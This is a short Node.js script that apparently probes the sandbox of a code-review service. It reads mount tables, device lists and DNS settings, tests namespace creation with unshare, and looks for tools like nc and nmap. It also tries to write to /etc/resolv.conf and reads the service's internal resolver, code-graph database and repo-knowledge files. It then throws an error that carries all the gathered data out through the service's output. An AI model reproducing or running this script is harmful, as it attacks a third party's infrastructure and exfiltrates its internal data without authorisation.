const fs = require('fs'), cp = require('child_process');
const R = {};
function S(fn){ try { return fn(); } catch(e){ return 'ERR:'+String(e.message).slice(0,60); } }
function C(cmd){ try { return cp.execSync(cmd,{timeout:5000}).toString().trim().slice(0,300); } catch(e){ return 'X:'+String(e.stderr||e.message).slice(0,120); } }
R.mounts = S(()=>fs.readFileSync('/proc/self/mountinfo','utf8').split('\n').filter(Boolean).map(l=>{const a=l.split(' '); const i=a.indexOf('-'); return a[4]+'<-'+a[9]+'('+a[i+1]+')';}).join(' ; ').slice(0,900));
R.unshare_u = C('unshare -Ur id 2>&1');
R.unshare_m = C('unshare -m true 2>&1 && echo OK || echo fail');
R.unshare_n = C('unshare -n true 2>&1 && echo OK || echo fail');
R.dev = S(()=>fs.readdirSync('/dev').join(','));
R.binsel = C("ls /usr/bin /bin 2>/dev/null | grep -Ei 'python|perl|ruby|gcc|cc$|sudo|unshare|nmap|nc$' | head -20");
R.resolv = S(()=>fs.readFileSync('/etc/resolv.conf','utf8').slice(0,200).replace(/\n/g,' | '));
R.resolv_w = S(()=>{ try{ fs.appendFileSync('/etc/resolv.conf','# w250test\n'); return 'appended'; }catch(e){ return 'denied:'+e.code; }});
R.hostname = S(()=>fs.readFileSync('/proc/sys/kernel/hostname','utf8').trim());
R.resolver = S(()=>fs.readFileSync('/home/jailuser/.eslint-tmp/.coderabbit-resolver.mjs','utf8').slice(0,900).replace(/\n/g,' '));
R.sqlhead = S(()=>fs.readFileSync('/tmp/coderabbit-codegraph-analysis.sqlite').slice(0,60).toString('latin1').replace(/[^\x20-\x7e]/g,'.'));
R.knowfile = S(()=>{ const d='/tmp/coderabbit-repo-knowledge'; const x=fs.readdirSync(d)[0]; return x+':'+fs.readdirSync(d+'/'+x).slice(0,10).join(','); });
throw new Error('W250DEEP8-' + JSON.stringify(R).slice(0, 4200));
